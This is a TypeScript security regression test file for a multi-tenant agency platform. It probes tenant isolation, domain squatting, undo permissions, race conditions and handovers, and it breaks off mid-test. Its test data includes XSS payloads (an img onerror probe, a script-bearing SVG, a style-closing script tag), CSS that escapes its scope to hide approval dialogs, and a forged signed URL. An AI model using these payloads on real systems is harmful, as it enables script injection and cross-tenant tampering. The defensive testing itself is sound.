// Copyright (c) 2026 Hachly Limited and contributors
// SPDX-License-Identifier: AGPL-3.0-only
// Additional terms: see LICENSE-EXCEPTION.md and NOTICE

import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import type { Outcome } from '../src/index.ts';
import {
  ADMIN,
  JUNIPER,
  KESTREL,
  OWNER,
  bootAccount,
  brandNamed,
  brands,
  brandsStayInTheirAccount,
  code,
  domainNeedsProof,
  entryOf,
  features,
  fresh,
  freshHost,
  lockedSettingHolds,
  newClient,
  ok,
  paymentAccountOf,
  plan,
  provenDomain,
  publishSending,
  rest,
  said,
  sellThrough,
  switchedOffLeavesMenu,
  withdrawnOfferStays,
  type AccountHarness,
  type BrandOut,
  type ClientOut,
} from './attack-account.ts';
import { loggedBy } from './attack-records.ts';

let h: AccountHarness;
let harborDigital: BrandOut;
let bay: BrandOut;
let kestrelBrand: BrandOut;
beforeAll(async () => {
  h = await bootAccount();
  harborDigital = await brandNamed(rest(h), 'Harbor Digital');
  bay = await brandNamed(rest(h), 'Bay');
  const own = (await brands(rest(h, KESTREL)))[0];
  if (!own) throw new Error('Kestrel has no Brand');
  kestrelBrand = own;
  await sellThrough(h, harborDigital.id);
});
afterAll(async () => {
  await h.drop();
});

const harbor = () => rest(h);
const kestrel = () => rest(h, KESTREL);
const kestrelId = () => h.world.account('Kestrel').id;
const juniper = () => rest(h, JUNIPER);
const juniperId = () => h.world.account('Juniper').id;

async function accountOf(subAccountId: string): Promise<string | undefined> {
  const { rows } = await h.pools.admin.query<{ account_id: string }>('SELECT account_id FROM sub_accounts WHERE id = $1', [subAccountId]);
  return rows[0]?.account_id;
}

async function offer(subAccountId: string, to: string = kestrelId()): Promise<{ id: string }> {
  return ok(await harbor().call('handovers.start', { subAccountId, toAccountId: to }), 'offering it');
}

describe("One Brand's settings and another Brand or Account", () => {
  it("Kestrel cannot list, read, change, delete or add domains to Harbor's Brands", async () => {
    await brandsStayInTheirAccount(h);
  });

  it('every Brand write from a Sub-account session is refused as forbidden, even for its Owner, and nothing changes', async () => {
    for (const who of ['Acme Admin', 'Acme Owner', OWNER]) {
      const d = rest(h, who, 'Acme');
      for (const [tool, input] of [
        ['brands.update', { id: harborDigital.id, name: fresh('Renamed') }],
        ['brands.css.set', { brandId: harborDigital.id, css: '.x { color: red; }' }],
        ['brands.wording.set', { brandId: harborDigital.id, words: { 'module.contacts': 'People' } }],
        ['brands.menu.update', { brandId: harborDigital.id, items: [] }],
        ['brands.layout.set', { brandId: harborDigital.id, kind: 'top' }],
        ['brands.domains.add', { brandId: harborDigital.id, host: freshHost('sub'), purpose: 'app' }],
        ['brands.create', { name: fresh('From Acme') }],
      ] as const) {
        expect(code(await d.call(tool, input)), `${who} calling ${tool} from Acme`).toBe('forbidden');
      }
    }
    expect((await brandNamed(harbor(), 'Harbor Digital')).name).toBe('Harbor Digital');
  });

  it("regression: a Sub-account's User reads another Brand's menu, with its hidden items and private links, by naming that Brand", async () => {
    const secret = `https://intranet-${Date.now()}.bay.example/pricing`;
    ok(
      await harbor().call('brands.menu.update', { brandId: bay.id, items: [{ key: 'staff-only', label: 'Staff pricing', link: { url: secret, openIn: 'app' } }, { key: 'payments', label: 'Payments', hidden: true }] }),
      "setting Bay's menu",
    );
    for (const who of ['Acme User', 'Acme Admin']) {
      const out = await rest(h, who, 'Acme').call('brands.menu.get', { brandId: bay.id });
      expect(JSON.stringify(out.ok ? out.data : {}), `${who} got Bay's menu: ${said(out)}`).not.toContain(secret);
      expect(out.ok && (out.data as { brandId: string }).brandId === bay.id, `${who} got Bay's menu`).toBe(false);
    }
  });

  it("regression: a Sub-account's User reads another Brand's onboarding checklist by naming that Brand", async () => {
    const step = fresh('Bay-only step');
    ok(await harbor().call('onboarding-checklists.update', { brandId: bay.id, steps: [{ title: step }] }), "setting Bay's checklist");
    const out = await rest(h, 'Acme User', 'Acme').call('onboarding-checklists.get', { brandId: bay.id });
    expect(JSON.stringify(out.ok ? out.data : {}), `Acme's User got Bay's checklist: ${said(out)}`).not.toContain(step);
  });

  it('wording is plain text: markup is saved as written and every read gives it back as those characters, never as markup; an unknown message key names itself', async () => {
    const markup = '<img src=x onerror=alert(1)>';
    ok(await harbor().call('brands.wording.set', { brandId: harborDigital.id, words: { 'module.contacts': markup } }), 'saving wording with markup');
    try {
      for (const [who, sub] of [['Acme User', 'Acme'], ['Acme Admin', 'Acme']] as const) {
        const menu = ok<{ items: { key: string; label: string }[] }>(await rest(h, who, sub).call('brands.menu.get', {}), `${who}'s menu`);
        const item = menu.items.find((i) => i.key === 'contacts');
        expect(item?.label, `${who}'s menu names Contacts with the characters as written`).toBe(markup);
        expect(Object.keys(item ?? {}).filter((k) => /html/i.test(k)), 'and no field carries it as HTML').toEqual([]);
      }
    } finally {
      ok(await harbor().call('brands.wording.set', { brandId: harborDigital.id, words: { 'module.contacts': '' } }), 'putting the original wording back');
    }
    const unknown = await harbor().call('brands.wording.set', { brandId: bay.id, words: { 'module.contacts': 'People', 'admin.secret': 'x' } });
    expect(code(unknown)).toBe('invalid_input');
    expect(unknown.ok ? '' : unknown.error.message).toContain('admin.secret');
  });

  it("an image link serves the Brand's own image only, SVG as a download never sniffed, and stops when the Brand is deleted", async () => {
    const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').toString('base64');
    const made = ok<{ id: string; logoUrl: string }>(await harbor().call('brands.create', { name: fresh('Logo'), logo: { contentType: 'image/svg+xml', contentBase64: svg } }), 'a Brand with a logo');
    const first = await h.fetch(made.logoUrl, { method: 'GET', headers: {} });
    expect(first.status).toBe(200);
    expect(first.headers.get('content-disposition') ?? '').toMatch(/^attachment/i);
    expect(first.headers.get('x-content-type-options')).toBe('nosniff');
    const [claims, mac] = (new URL(made.logoUrl).pathname.split('/').pop() ?? '').split('.');
    const forged = JSON.parse(Buffer.from(claims ?? '', 'base64url').toString('utf8')) as Record<string, unknown>;
    forged['b'] = kestrelBrand.id;
    forged['a'] = kestrelId();
    const forgedUrl = made.logoUrl.replace(claims ?? '', Buffer.from(JSON.stringify(forged)).toString('base64url'));
    expect((await h.fetch(forgedUrl, { method: 'GET', headers: {} })).status, `a forged link with the old signature ${mac ?? ''}`).toBe(404);
    ok(await harbor().call('brands.delete', { id: made.id }), 'deleting the Brand');
    expect((await h.fetch(made.logoUrl, { method: 'GET', headers: {} })).status).toBe(404);
  });
});

describe('Agency CSS (scoped to the main area, nothing over an approval)', () => {
  it('CSS that closes a block it never opened, or carries markup, is refused with its line, and the CSS saved before stays', async () => {
    ok(await harbor().call('brands.css.set', { brandId: bay.id, css: '.card { color: #123456; }' }), 'saving CSS');
    for (const css of ['.a { color: red; }\n} .approval { display: none; }', '</style><script>alert(1)</script>', '.a { color: red;', '/* never closed']) {
      const out = await harbor().call('brands.css.set', { brandId: bay.id, css });
      expect(code(out), `saving ${JSON.stringify(css)}`).toBe('invalid_input');
    }
  });

  it('regression: an escaped brace passes the CSS check, so CSS that closes its scope wrapper and restyles approvals is saved', async () => {
    const escaping = '.x\\{ }\n[role="dialog"], .approval { opacity: 0 !important; }';
    const out = await harbor().call('brands.css.set', { brandId: bay.id, css: escaping });
    expect(code(out), `the escaping CSS was saved: ${said(out)}`).toBe('invalid_input');
  });
});

describe('Domains and email domains', () => {
  it("a verified domain of Harbor's is refused to Kestrel as taken, without naming Harbor", async () => {
    const host = freshHost('app');
    await provenDomain(h, harbor(), bay.id, host, 'app');
    const out = await kestrel().call('brands.domains.add', { brandId: kestrelBrand.id, host, purpose: 'app' });
    expect(code(out)).toBe('invalid_input');
    expect(out.ok ? '' : out.error.message).not.toMatch(/Harbor|Bay/);
    expect((await brandNamed(harbor(), 'Bay')).appHost).toBe(host);
  });

  it('a domain is verified only by its own ownership record', async () => {
    await domainNeedsProof(h);
  });

  it("regression: an Account that never proved a domain holds it as pending, so the domain's real owner can never add it", async () => {
    const host = freshHost('squat');
    ok(await kestrel().call('brands.domains.add', { brandId: kestrelBrand.id, host, purpose: 'app' }), 'Kestrel adding the domain');
    const out = await harbor().call('brands.domains.add', { brandId: bay.id, host, purpose: 'app' });
    expect(out.ok, `Harbor, which owns ${host}, could not add it: ${said(out)}`).toBe(true);
  });

  it("regression: Kestrel sends its system email from the domain Harbor set up for Bay, proving nothing", async () => {
    const domain = freshHost('mail');
    publishSending(h.dns, domain);
    await provenDomain(h, harbor(), bay.id, domain, 'email');
    ok(await harbor().call('brands.email-domain.set', { brandId: bay.id, domain }), "Harbor making it Bay's email domain");
    const out = await kestrel().call('brands.email-domain.set', { brandId: kestrelBrand.id, domain });
    expect(code(out), `Kestrel took Harbor's email domain: ${said(out)}`).toBe('invalid_input');
  });

  it("regression: undoing a Brand's deletion brings back its link domain after another Account verified it, so the Brand's links go to that Account's domain", async () => {
    const brand = ok<{ id: string }>(await harbor().call('brands.create', { name: fresh('Links') }), 'a Brand');
    const host = freshHost('links');
    await provenDomain(h, harbor(), brand.id, host, 'links');
    ok(await harbor().call('brands.links.set', { brandId: brand.id, host }), 'setting the link domain');
    const deleted = await harbor().call('brands.delete', { id: brand.id });
    await provenDomain(h, kestrel(), kestrelBrand.id, host, 'links');
    const undone = await harbor().call('activity-log.undo', { entryId: entryOf(deleted, 'deleting the Brand') });
    const back = (await brands(harbor())).find((b) => b.id === brand.id);
    expect(
      undone.ok && back?.linkHost === host,
      `the Brand is back with ${back?.linkHost ?? '(none)'} as its link host, which is Kestrel's domain, and its domains are ${JSON.stringify(back?.domains ?? [])}`,
    ).toBe(false);
  });

  it("regression: a deleted Brand's domains are removed with no line of their own, so undoing the deletion does not bring them back", async () => {
    const brand = ok<{ id: string }>(await harbor().call('brands.create', { name: fresh('Domains') }), 'a Brand');
    const host = freshHost('portal');
    await provenDomain(h, harbor(), brand.id, host, 'portal');
    const deleted = await harbor().call('brands.delete', { id: brand.id });
    ok(await harbor().call('activity-log.undo', { entryId: entryOf(deleted, 'deleting the Brand') }), 'undoing the deletion');
    const back = (await brands(harbor())).find((b) => b.id === brand.id);
    expect(back?.domains.map((d) => [d.host, d.status]), 'the Brand came back without its verified domain').toEqual([[host, 'verified']]);
  });
});

describe('Sub-account staff and what the Account manages', () => {
  it("Sub-account staff are refused the Account's client, plan, rebilling and closing tools, at Account scope and from their Sub-account", async () => {
    const acme = h.world.subAccount('Acme').id;
    for (const [who, place] of [
      ['Acme Admin', null],
      ['Acme Owner', null],
      ['Acme Admin', 'Acme'],
      ['Acme Owner', 'Acme'],
    ] as const) {
      const d = rest(h, who, place);
      for (const [tool, input] of [
        ['clients.list', {}],
        ['clients.settings.lock', { id: acme, settings: ['name'], locked: false }],
        ['clients.pause', { id: acme }],
        ['client-plans.create', { brandId: harborDigital.id, name: 'Free', price: { amountMicros: 0, currency: 'USD' }, interval: 'month' }],
        ['rebilling.set', { target: { subAccountId: acme }, item: 'texts', rebill: false, currency: 'EUR' }],
        ['accounts.close', { confirmName: 'Harbor' }],
        ['handovers.lock.set', { locked: false }],
        ['brands.list', {}],
      ] as const) {
        expect(code(await d.call(tool, input)), `${who} ${place ? 'in Acme' : 'at Account scope'} calling ${tool}`).toBe('forbidden');
      }
    }
  });

  it("Harbor's lock on Acme's name holds against Acme's own Admin", async () => {
    await lockedSettingHolds(h);
  });

  it("Acme's Admin cannot undo Harbor's lock on Acme, nor Harbor's switch of a module", async () => {
    const acme = h.world.subAccount('Acme').id;
    const lock = await harbor().call('clients.settings.lock', { id: acme, settings: ['timeZone'], locked: true });
    const off = await harbor().call('clients.features.set', { target: { subAccountId: acme }, features: { memberships: false } });
    for (const entry of [entryOf(lock, 'locking'), entryOf(off, 'switching off')]) {
      expect(code(await rest(h, 'Acme Admin', 'Acme').call('activity-log.undo', { entryId: entry }))).not.toBe('ok');
    }
    const after = await features(h, acme);
    expect(after['memberships']).toBe(false);
    expect(code(await rest(h, 'Acme Admin', 'Acme').call('clients.update', { id: acme, timeZone: 'Asia/Tokyo' }))).toBe('forbidden');
    expect(code(await rest(h, 'Acme Admin', 'Acme').call('clients.features.set', { target: { subAccountId: acme }, features: { memberships: true } }))).toBe('forbidden');
  });

  it("a module Harbor switched off leaves Acme's menu", async () => {
    await switchedOffLeavesMenu(h);
  });

  it("Acme's Admin cannot move Acme to another Brand, switch a Client plan's modules, or reach another Sub-account", async () => {
    const acme = h.world.subAccount('Acme').id;
    const d = rest(h, 'Acme Admin', 'Acme');
    expect(code(await d.call('clients.update', { id: acme, brandId: bay.id }))).toBe('forbidden');
    const p = await plan(h, harborDigital.id, ['contacts']);
    expect(code(await d.call('clients.features.set', { target: { clientPlanId: p.id }, features: { payments: true } }))).toBe('forbidden');
    expect(code(await d.call('clients.update', { id: h.world.subAccount('Birch').id, name: 'Mine' }))).toBe('not_found');
    expect(code(await d.call('clients.features.set', { target: { subAccountId: h.world.subAccount('Birch').id }, features: { payments: false } }))).toBe('not_found');
  });
});

describe('Client plans and module switches', () => {
  it("regression: a Sub-account Admin who switched a module on before the Client plan applied keeps it, though the plan leaves it off", async () => {
    const cedar = h.world.subAccount('Cedar').id;
    ok(await rest(h, 'Cedar Admin', 'Cedar').call('clients.features.set', { target: { subAccountId: cedar }, features: { payments: true } }), "Cedar's Admin switching Payments on");
    const basic = await plan(h, harborDigital.id, ['contacts']);
    ok(await harbor().call('client-plans.assign', { subAccountId: cedar, clientPlanId: basic.id }), 'putting Cedar on a Contacts-only plan');
    const on = await features(h, cedar);
    expect(on['opportunities'], "the plan's switches apply").toBe(false);
    expect(on['payments'], 'Payments is still on for Cedar, which its plan leaves off').toBe(false);
    const menu = ok<{ items: { key: string }[] }>(await rest(h, 'Cedar User', 'Cedar').call('brands.menu.get', {}), "Cedar's menu");
    expect(menu.items.map((i) => i.key)).not.toContain('payments');
  });

  it("a plan's modules hold against the Sub-account's Admin, and only the Brand's own plans apply", async () => {
    const client = await newClient(h, harborDigital.id);
    const basic = await plan(h, harborDigital.id, ['contacts']);
    ok(await harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id }), 'assigning');
    expect((await features(h, client.id))['opportunities']).toBe(false);
    const baysPlan = await plan(h, bay.id, ['contacts', 'opportunities']);
    const other = await newClient(h, harborDigital.id);
    expect(code(await harbor().call('client-plans.assign', { subAccountId: other.id, clientPlanId: baysPlan.id }))).toBe('invalid_input');
    expect(code(await harbor().call('client-plans.change', { subAccountId: client.id, clientPlanId: baysPlan.id }))).toBe('invalid_input');
    expect(code(await kestrel().call('client-plans.assign', { subAccountId: other.id, clientPlanId: basic.id }))).toBe('not_found');
  });

  it('regression: putting a Sub-account on a Client plan twice at once makes two subscriptions', async () => {
    const basic = await plan(h, harborDigital.id, ['contacts']);
    const counts: number[] = [];
    for (let i = 0; i < 5; i++) {
      const client = await newClient(h, harborDigital.id);
      await Promise.all([1, 2].map(() => harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id })));
      const { rows } = await h.pools.admin.query<{ n: number }>('SELECT count(*)::int AS n FROM plan_subscriptions WHERE sub_account_id = $1', [client.id]);
      counts.push(rows[0]?.n ?? 0);
    }
    expect(counts, 'subscriptions per Sub-account after two assignments at once').toEqual([1, 1, 1, 1, 1]);
  });

  it('regression: deleting a Sub-account while it is put on a Client plan leaves a trashed Sub-account with a subscription', async () => {
    const basic = await plan(h, harborDigital.id, ['contacts']);
    const both: string[] = [];
    for (let i = 0; i < 5; i++) {
      const client = await newClient(h, harborDigital.id);
      const [deleted, assigned] = await Promise.all([
        harbor().call('clients.delete', { id: client.id, confirmName: client.name }),
        harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id }),
      ]);
      if (deleted.ok && assigned.ok) both.push(client.name);
    }
    expect(both, 'Sub-accounts both deleted and put on a plan').toEqual([]);
  });

  it('a Sub-account on a plan cannot be deleted until the subscription is cancelled', async () => {
    const client = await newClient(h, harborDigital.id);
    const basic = await plan(h, harborDigital.id, ['contacts']);
    ok(await harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id }), 'assigning');
    expect(code(await harbor().call('clients.delete', { id: client.id, confirmName: client.name }))).toBe('invalid_input');
    ok(await harbor().call('client-plans.cancel', { subAccountId: client.id }), 'cancelling');
    ok(await harbor().call('clients.delete', { id: client.id, confirmName: client.name }), 'deleting');
  });

  it('prices: negative plan prices, fees, resale prices and overrides, markups below our price, and products we do not sell are refused', async () => {
    const neg = { amountMicros: -1, currency: 'USD' };
    expect(code(await harbor().call('client-plans.create', { brandId: harborDigital.id, name: fresh('Neg'), price: neg, interval: 'month' }))).toBe('invalid_input');
    expect(code(await harbor().call('client-plans.create', { brandId: harborDigital.id, name: fresh('Fee'), price: { amountMicros: 1, currency: 'USD' }, interval: 'month', setupFee: neg }))).toBe('invalid_input');
    expect(code(await harbor().call('reselling.price.set', { productKey: 'reputation-ai', brandId: bay.id, price: neg }))).toBe('invalid_input');
    expect(code(await harbor().call('reselling.price.set', { productKey: 'wallet-top-up', brandId: bay.id, price: { amountMicros: 1, currency: 'USD' } }))).toBe('invalid_input');
    expect(code(await harbor().call('reselling.price.set', { productKey: 'reputation-ai', brandId: kestrelBrand.id, price: { amountMicros: 1, currency: 'USD' } }))).toBe('invalid_input');
    for (const markupBps of [9_999, 0, -20_000]) {
      expect(code(await harbor().call('rebilling.set', { target: { brandId: bay.id }, item: 'texts', rebill: true, markupBps })), `markup ${markupBps}`).toBe('invalid_input');
    }
    const client = await newClient(h, harborDigital.id);
    const basic = await plan(h, harborDigital.id, ['contacts']);
    ok(await harbor().call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id }), 'assigning');
    expect(code(await harbor().call('client-plans.price-override.set', { subAccountId: client.id, price: neg }))).toBe('invalid_input');
    expect(code(await harbor().call('client-plans.price-override.set', { subAccountId: client.id, price: { amountMicros: 1, currency: 'EUR' } }))).toBe('invalid_input');
  });

  it('regression: a trial, seat count or markup too large for the database fails as internal instead of naming the field', async () => {
    const huge = 3_000_000_000;
    const outs = [
      await harbor().call('client-plans.create', { brandId: harborDigital.id, name: fresh('Huge'), price: { amountMicros: 1, currency: 'USD' }, interval: 'month', trialDays: huge }),
      await harbor().call('client-plans.create', { brandId: harborDigital.id, name: fresh('Huge'), price: { amountMicros: 1, currency: 'USD' }, interval: 'month', seats: huge }),
      await harbor().call('rebilling.set', { target: { brandId: bay.id }, item: 'calls', rebill: true, markupBps: huge }),
    ];
    expect(outs.map(code)).toEqual(['invalid_input', 'invalid_input', 'invalid_input']);
  });
});

describe("A Brand whose Payment account's provider runs no subscription page", () => {
  it("regression: a plan's assignment and sign-up answer a /pay link that opens nothing, and keep the subscription and the sign-up", async () => {
    const a = await bootAccount({ payments: { subscriptionPages: false } });
    try {
      const brand = await brandNamed(rest(a), 'Harbor Digital');
      await sellThrough(a, brand.id);
      const paymentAccountId = paymentAccountOf(a.world.account('Harbor').id);
      const basic = await plan(a, brand.id, ['contacts']);
      const client = await newClient(a, brand.id);
      const namesTheAccount = (outcome: Outcome) => !outcome.ok && outcome.error.code === 'invalid_input' && (outcome.error.fields ?? []).some((f) => f.path === 'paymentAccountId' && f.message.includes(paymentAccountId));

      const assigned = await rest(a).call('client-plans.assign', { subAccountId: client.id, clientPlanId: basic.id });
      expect(namesTheAccount(assigned), `staff putting a Sub-account on the plan: ${said(assigned)}`).toBe(true);
      const staffCheckout = await rest(a).call('client-plans.checkout', { clientPlanId: basic.id, businessName: fresh('Staff signup'), email: 'staff-signup@example.com' });
      expect(namesTheAccount(staffCheckout), `staff opening the plan's checkout: ${said(staffCheckout)}`).toBe(true);

      const business = fresh('Visitor signup');
      const visited = await a.anonymous('Harbor Digital').driver('rest').call('client-plans.checkout', { clientPlanId: basic.id, businessName: business, email: 'visitor-signup@example.com' });
      expect(code(visited), `a visitor at the Brand's sign-up: ${said(visited)}`).toBe('invalid_input');
      expect(visited.ok ? '' : visited.error.message, 'what the visitor is told').toBe("This business can't take sign-ups online right now.");

      const count = async (sql: string, values: unknown[]) => (await a.pools.admin.query<{ n: number }>(sql, values)).rows[0]?.n ?? -1;
      expect(
        {
          subscriptions: await count('SELECT count(*)::int AS n FROM plan_subscriptions WHERE sub_account_id = $1', [client.id]),
          signups: await count('SELECT count(*)::int AS n FROM plan_signups WHERE client_plan_id = $1', [basic.id]),
          clients: await count('SELECT count(*)::int AS n FROM sub_accounts WHERE name = $1', [business]),
          pages: a.fakes.payments.subscriptions.size,
        },
        'what was kept',
      ).toEqual({ subscriptions: 0, signups: 0, clients: 0, pages: 0 });
    } finally {
      await a.drop();
    }
  }, 180_000);
});

describe('Undo after a later change', () => {
  it("regression: undoing a Sub-account's move to another Brand, after its old Brand was deleted, puts it back in the deleted Brand", async () => {
    const old = ok<{ id: string }>(await harbor().call('brands.create', { name: fresh('Old') }), 'a Brand');
    const client = await newClient(h, old.id);
    const moved = await harbor().call('clients.update', { id: client.id, brandId: harborDigital.id });
    ok(await harbor().call('brands.delete', { id: old.id }), 'deleting the emptied Brand');
    await harbor().call('activity-log.undo', { entryId: entryOf(moved, 'moving the Sub-account') });
    const listed = ok<{ clients: ClientOut[] }>(await harbor().call('clients.list', {}), 'listing').clients.find((c) => c.id === client.id);
    const live = (await brands(harbor())).map((b) => b.id);
    expect(live, `the Sub-account is in Brand ${listed?.brandId ?? '(none)'}, which was deleted`).toContain(listed?.brandId);
  });

  it("an undo of a Brand change after a later change to the Brand is a conflict, and the later change stays", async () => {
    const brand = ok<{ id: string }>(await harbor().call('brands.create', { name: fresh('Colours') }), 'a Brand');
    const first = await harbor().call('brands.update', { id: brand.id, colours: { primary: '#111111' } });
    ok(await harbor().call('brands.css.set', { brandId: brand.id, css: '.later { color: #222222; }' }), 'a later change');
    expect(code(await harbor().call('activity-log.undo', { entryId: entryOf(first, 'the first change') }))).toBe('invalid_input');
    const now = (await brands(harbor())).find((b) => b.id === brand.id) as { colours?: { primary: string } } | undefined;
    expect(now?.colours?.primary).toBe('#111111');
  });

  it('a bulk change is undone in one step, leaving a Sub-account changed since as a conflict', async () => {
    const a = await newClient(h);
    const b = await newClient(h);
    const tag = fresh('bulk');
    const started = await harbor().call('clients.bulk.start', { subAccountIds: [a.id, b.id], change: { addTags: [tag] } });
    ok(await harbor().call('clients.update', { id: b.id, name: fresh('Renamed') }), 'a later change to one');
    const undone = ok<{ conflicts: { recordId: string }[] }>(await harbor().call('activity-log.undo', { entryId: entryOf(started, 'the bulk change') }), 'undoing');
    expect(undone.conflicts.map((c) => c.recordId)).toEqual([b.id]);
    const listed = ok<{ clients: ClientOut[] }>(await harbor().call('clients.list', { tag }), 'listing by tag').clients.map((c) => c.id);
    expect(listed).toEqual([b.id]);
  });
});

describe('Owner-only actions and undo', () => {
  it('only an Owner closes, locks handovers or offers a Sub-account', async () => {
    const client = await newClient(h);
    for (const who of [ADMIN, 'Sam']) {
      const d = rest(h, who);
      expect(code(await d.call('accounts.close', { confirmName: 'Harbor' })), `${who} closing`).toBe('forbidden');
      expect(code(await d.call('handovers.lock.set', { locked: true })), `${who} locking`).toBe('forbidden');
      expect(['forbidden', 'not_found'], `${who} offering`).toContain(code(await d.call('handovers.start', { subAccountId: client.id, toAccountId: kestrelId() })));
    }
  });

  it("regression: an Admin unlocks handovers by undoing the Owner's lock, though only an Owner may lock or unlock them", async () => {
    const locked = await harbor().call('handovers.lock.set', { locked: true });
    const out = await rest(h, ADMIN).call('activity-log.undo', { entryId: entryOf(locked, 'locking handovers') });
    await harbor().call('handovers.lock.set', { locked: false });
    expect(code(out), `the Admin undid the Owner's lock: ${said(out)}`).toBe('forbidden');
  });

  it("regression: an Admin offers a Sub-account to another Account again by undoing the Owner's withdrawal", async () => {
    const client = await newClient(h);
    const made = await offer(client.id);
    const withdrawn = await harbor().call('handovers.cancel', { id: made.id });
    const out = await rest(h, ADMIN).call('activity-log.undo', { entryId: entryOf(withdrawn, 'withdrawing') });
    expect(code(out), `the Admin reopened the offer: ${said(out)}`).toBe('forbidden');
  });

  it('closing an Account changes only times (closed, purge and paused), and its undo sets each back to none', async () => {
    const juniperSub = h.world.subAccount('Juniper').id;
    const state = async () => {
      const { rows } = await h.pools.admin.query<Record<string, boolean>>(
        `SELECT a.closed_at IS NOT NULL AS closed, coalesce(s.closed_at IS NOT NULL, false) AS "stateClosed", coalesce(s.purge_at IS NOT NULL, false) AS purge,
                sa.paused_at IS NOT NULL AS paused, coalesce(c.paused_at IS NOT NULL, false) AS "settingsPaused"
           FROM accounts a JOIN sub_accounts sa ON sa.account_id = a.id AND sa.id = $2
           LEFT JOIN account_state s ON s.account_id = a.id LEFT JOIN client_settings c ON c.account_id = a.id AND c.sub_account_id = sa.id
          WHERE a.id = $1`,
        [juniperId(), juniperSub],
      );
      return rows[0];
    };
    const none = { closed: false, stateClosed: false, purge: false, paused: false, settingsPaused: false };
    expect(await state(), 'Juniper is open, its business running').toEqual(none);
    try {
      const { outcome, lines } = await loggedBy(h, 'accounts.close', () => juniper().call('accounts.close', { confirmName: 'Juniper' }));
      const changed = lines.map((line) => {
        const before = (line.before ?? {}) as Record<string, unknown>;
        const after = (line.after ?? {}) as Record<string, unknown>;
        return { kind: line.kind, changed: Object.keys({ ...before, ...after }).filter((key) => JSON.stringify(before[key]) !== JSON.stringify(after[key])).sort() };
      });
      expect(changed, `the close's lines (${said(outcome)}) change only times`).toEqual([
        { kind: 'account', changed: ['closedAt', 'purgeAt'] },
        { kind: 'client', changed: ['pausedAt'] },
      ]);
      expect(await state(), 'closed, its purge set and its business paused').toEqual({ closed: true, stateClosed: true, purge: true, paused: true, settingsPaused: true });
      const undone = await juniper().call('activity-log.undo', { entryId: entryOf(outcome, 'closing') });
      expect(code(undone), `undoing the close: ${said(undone)}`).toBe('ok');
      expect(await state(), 'open again, no purge, its business running').toEqual(none);
    } finally {
      await juniper().call('accounts.reopen', {});
      await juniper().call('clients.resume', { id: juniperSub });
    }
  });
});

describe('Handovers', () => {
  it('a withdrawn offer cannot be accepted', async () => {
    await withdrawnOfferStays(h);
  });

  it('an offer is accepted once, only by the Account offered it, cannot be withdrawn after, and accepting again is kept', async () => {
    {
      const client = await newClient(h);
      const made = await offer(client.id);
      expect(code(await harbor().call('handovers.accept', { id: made.id })), 'Harbor accepting its own offer').toBe('not_found');
      const both = await Promise.all([kestrel().call('handovers.accept', { id: made.id }), kestrel().call('handovers.accept', { id: made.id })]);
      expect(both.map(code).sort()).toEqual(['ok', 'ok']);
      expect(await accountOf(client.id)).toBe(kestrelId());
      expect(code(await harbor().call('handovers.cancel', { id: made.id }))).toBe('invalid_input');
      expect(code(await kestrel().call('handovers.accept', { id: made.id }))).toBe('ok');
      const accepted = both.find((o) => o.ok && typeof (o.operation as { entryId?: string } | null)?.entryId === 'string');
      if (!accepted) throw new Error(`no acceptance acted: ${JSON.stringify(both)}`);
      expect(code(await kestrel().call('activity-log.undo', { entryId: entryOf(accepted, 'the acceptance') })), 'undoing the acceptance').not.toBe('ok');
      expect(code(await harbor().call('clients.update', { id: client.id, name: 'Still mine' }))).toBe('not_found');
    }
  });

  it('an offer to the same Account, or to one that does not exist, is refused', async () => {
    const client = await newClient(h);
    expect(code(await harbor().call('handovers.start', { subAccountId: client.id, toAccountId: h.world.account('Harbor').id }))).toBe('invalid_input');
    expect(code(await harbor().call('handovers.start', { subAccountId: client.id, toAccountId: client.id }))).toBe('invalid_input');
  });

  it('regression: an undone withdrawal shows the offer open again, but the Account offered it can no longer accept it', async () => {
    const client = await newClient(h);
    const made = await offer(client.id);
    const withdrawn = await harbor().call('handovers.cancel', { id: made.id });
    ok(await harbor().call('activity-log.undo', { entryId: entryOf(withdrawn, 'withdrawing') }), 'the Owner undoing the withdrawal');
    expect(ok<{ status: string }>(await kestrel().call('handovers.get', { id: made.id }), 'reading').status).toBe('open');
    const accepted = await kestrel().call('handovers.accept', { id: made.id });
    expect(accepted.ok, `an open offer could not be accepted: ${said(accepted)}`).toBe(true);
  });

  it('regression: withdrawing an offer while the other Account accepts it deadlocks, and the withdrawal fails as internal', async () => {
    const codes: string[] = [];
    {
      for (let i = 0; i < 3; i++) {
        const client = await newClient(h);
        const made = await offer(client.id);
        const [accepted, withdrawn] = await Promise.all([kestrel().call('handovers.accept', { id: made.id }), harbor().call('handovers.cancel', { id: made.id })]);
        expect(accepted.ok && withdrawn.ok, 'both the acceptance and the withdrawal went through').toBe(false);
        codes.push(code(accepted), code(withdrawn));
      }
    }
    expect(codes, 'one of the two is refused plainly, never as internal').not.toContain('internal');
  });

  it("regression: the Account offered a Sub-account cannot decline it, and the open offer stops it from closing", async () => {
    const client = await newClient(h);
    const made = await offer(client.id);
    const declined = await kestrel().call('handovers.cancel', { id: made.id });
    const closed = declined.ok ? null : await kestrel().call('accounts.close', { confirmName: 'Kestrel' });
    if (closed?.ok) ok(await kestrel().call('accounts.reopen', {}), 'reopening Kestrel');
    else if (!declined.ok) ok(await harbor().call('handovers.cancel', { id: made.id }), 'withdrawing the offer');
    expect(declined.ok || closed?.ok, `Kestrel could neither decline (${said(declined)}) nor close (${closed ? said(closed) : ''})`).toBe(true);
  });

  it("regression: Juniper, whose Plan holds one business, takes a second one by accepting a handover", async () => {
    const before = ok<{ count: number }>(await juniper().call('clients.list', {}), "Juniper's clients").count;
    expect(code(await juniper().call('clients.create', { name: fresh('Second'), timeZone: 'UTC' })), 'creating a second business').toBe('invalid_input');
    const client = await newClient(h);
    const made = await offer(client.id, juniperId());
    const accepted = await juniper().call('handovers.accept', { id: made.id });
    const after = ok<{ count: number }>(await juniper().call('clients.list', {}), "Juniper's clients").count;
    expect([code(accepted), after], `Juniper held ${before} and now holds ${after}`).toEqual(['invalid_input', before]);
  });

  it("regression: a Sub-account handed over keeps the old Account's Client plan subscription, which the new Account sees and cannot read", async () => {
